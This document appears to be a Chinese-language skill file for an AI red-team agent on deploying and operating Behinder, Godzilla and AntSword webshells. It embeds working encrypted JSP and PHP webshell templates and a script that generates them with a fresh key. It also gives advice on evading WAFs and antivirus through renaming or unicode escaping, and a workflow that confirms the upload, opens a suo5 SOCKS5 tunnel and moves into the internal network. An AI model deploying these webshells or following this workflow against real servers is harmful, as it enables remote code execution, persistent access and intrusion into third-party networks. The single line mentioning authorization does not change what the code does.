---
name: webshell-toolkit
description: 冰蝎 / 哥斯拉 / 中国蚁剑 的启动与用法，用于上传并管理 WebShell、维持访问、操作目标服务器
whenToUse: 已获得上传点/文件写入/命令执行，需要落地并操作 WebShell 时
role: exploit
enabled: true
---

# WebShell 工具包

> **本机现状（2026-12-13 实测）**：`~/.dsh/redteam/toolkit/` 目录**不存在**——冰蝎、哥斯拉、
> 蚁剑、VPS 私钥全部缺失。旧技能里写的 `$DSH_HOME/redteam/toolkit/Behinder/...` 一律无效。
> Java 在（`openjdk 21.0.13`），缺的只是那几个 jar 与模板目录。
>
> **本技能已改成自包含**：冰蝎马模板直接内嵌在下面，不依赖任何目录；
> GUI 客户端（冰蝎/哥斯拉/蚁剑 jar）需要时由人自行放置，放好后把路径填进本文末尾的「本机路径登记表」。

## 铁律：落地必须是冰蝎马 / 哥斯拉马（加密马）

**用户要在控制台用冰蝎/哥斯拉客户端直连使用这个入口**，所以：
- **默认只落地冰蝎马（Behinder）或哥斯拉马（Godzilla）的加密马**，并把 `shell_type` + `pass_key` 落库（`redteam_webshell_add`）。
- **一句话马（`?cmd=`）/ 自研马 / 内存马不算交付**：用户连不上、无法交互操作。只能作为**临时中转**（例如只为投递真正的马或建隧道），且必须在 note 里写明"临时中转，非交付入口"。
- 哥斯拉 GUI 生成需要人在场；**优先用下面「内嵌模板生成冰蝎马」的方式**，一条命令就能产出可交付的马。

## 内嵌模板：无依赖生成冰蝎马（推荐，可脚本化）

冰蝎马的密钥 = `md5(连接密码)` 的**前 16 位**。下面的 JSP / PHP 模板就是冰蝎 v4 的标准载荷，
只需把 `e45e329feb5d925b` 替换成你的密钥即可 —— 不需要任何本机 jar 或模板目录。

```bash
PASS='Rt@2026#xz'                                   # 连接密码，随机生成，别用 rebeyond
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)    # 冰蝎要求 32 位 md5 的前 16 位
echo "连接密码 $PASS ｜ 密钥 $KEY"                    # 两者都写进 runs/ 与 redteam_webshell_add

mkdir -p runs/ws
cat > runs/ws/shell.jsp <<'JSP'
<%@page import="java.util.*,javax.crypto.*,javax.crypto.spec.*"%>
<%!class U extends ClassLoader{U(ClassLoader c){super(c);}
public Class g(byte[] b){return super.defineClass(b,0,b.length);}}%>
<%if(request.getMethod().equals("POST")){
  String k="e45e329feb5d925b";
  session.putValue("u",k);
  Cipher c=Cipher.getInstance("AES");
  c.init(2,new SecretKeySpec(k.getBytes(),"AES"));
  new U(this.getClass().getClassLoader()).g(
    c.doFinal(new sun.misc.BASE64Decoder().decodeBuffer(request.getReader().readLine()))
  ).newInstance().equals(pageContext);
}%>
JSP

cat > runs/ws/shell.php <<'PHP'
<?php
$key = "e45e329feb5d925b";
session_start();
if (!isset($_SESSION['k'])) $_SESSION['k'] = $key;
$post = file_get_contents("php://input");
if ($post) {
    $post = openssl_decrypt($post, "AES128", $_SESSION['k'], OPENSSL_RAW_DATA);
    $arr = explode('|', $post);
    $func = array_shift($arr);
    if (function_exists($func)) { call_user_func_array($func, $arr); }
}
?>
PHP

# 一条命令换密钥
sed -i "s/e45e329feb5d925b/$KEY/g" runs/ws/shell.jsp runs/ws/shell.php
grep -c "$KEY" runs/ws/shell.jsp runs/ws/shell.php    # 期望各 1
```

- 默认密钥 `e45e329feb5d925b` = `md5("rebeyond")[:16]` —— **必须换成自己的密码**，用默认密码等于把马送给防守方。
- 目标有 WAF / 查杀时：把 JSP 里的类名、方法名做无意义重命名，或用 unicode 转义（`shell_uni.jsp` 的密钥是 `\\u00xx` 逐字符转义形式，要用 python 生成）。
- 上面两份模板是冰蝎 v4 的通信协议基线；**版本差异**：v4.0.6+ 增加了自定义加密器选项，若目标环境的冰蝎客户端版本更高，用它自带的「生成」功能产出的马兼容性最好。

## 上传后必须验证"用户能连上"

1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` → 预期 200。
   **不要用 GET 带 `?cmd=` 去测**，冰蝎/哥斯拉马不响应明文命令，那样只会得到 200 或 500 的空响应，证明不了任何事。
2. 用冰蝎或哥斯拉 GUI 新建连接（URL + 连接密码）点「测试连接」→ 通了才算成功；通了再用虚拟终端执行 `id/whoami`。
3. 落库必须写全：`url`、`shell_type=behinder|godzilla`、`pass_key=连接密码`、`privilege`、`secret_ref`（证据文件）；随后**立刻建 suo5 隧道**（技能 `suo5-tunnel`）。

## 客户端一览（需要时由人放置，放好后登记路径）

| 工具 | 用途 | 状态 |
|---|---|---|
| 冰蝎 Behinder v4.x | AES 加密流量，JSP/PHP/ASPX | ❌ 本机未安装 |
| 哥斯拉 Godzilla v4.x | JSP/PHP/ASPX 全加密 payload，功能更全 | ❌ 本机未安装 |
| 中国蚁剑 AntSword | 轻量管理，插件生态 | ❌ 本机未安装 |
| suo5 | WebShell → SOCKS5 隧道，**唯一必须有的** | ✅ `suo5`（`/usr/bin/suo5` v2.2.0） |

> 隧道这一环不强依赖 GUI：`suo5` 只需 WebShell 的 URL，命令行就能建（见技能 `suo5-tunnel`）。
> 也就是说 **即使三个 GUI 都没装，只要有 suo5 + 一个能用的马，内网突破这条路是通的**。

## 本机路径登记表（装好后填这里，后续技能都从这里读）

```bash
# 填好后把这段 source 进 shell，或写进 ~/.bashrc
export WS_BEHINDER_JAR=""      # 例：~/tools/Behinder/Behinder.jar
export WS_GODZILLA_JAR=""      # 例：~/tools/Godzilla/godzilla.jar
export WS_ANTSWORD_BIN=""      # 例：~/tools/AntSword/antsword
```

## 典型流程（授权演练）

1. 找到上传点 / 文件写入 / RCE → 用上面的模板生成马（随机密码）
2. 上传 → curl 确认 200 → GUI 测连 → 虚拟终端 `id`
3. `redteam_webshell_add` 落库（url / shell_type / pass_key / privilege / secret_ref）
4. `suo5 -t <url> -l 127.0.0.1:1080 -m socks5` 建隧道
5. `redteam_tunnel_add`（kind=suo5，entry_kind=target-http）+ `redteam_session_check` 验证真通
6. 走隧道做内网（技能 `gogo-intranet` / `fscan-intranet`）

## 反知识

- 「HTTP 200」≠「马能用」。冰蝎马对任何 POST 都会返回 200，哪怕密钥错了（它只是解不出指令）。
- 「上传成功」≠「能执行」。很多上传点会把内容重编码（图片处理链），马的字节被改写后密钥对不上。
  判据：上传后把文件**下载回来**比对字节（技能 `hunt-file-upload` 的 `rule-image-upload-reencode-kills-webshell`）。
- 「装了蚁剑」≠「能连冰蝎马」。两者协议不同，蚁剑默认不认冰蝎的 AES 载荷。
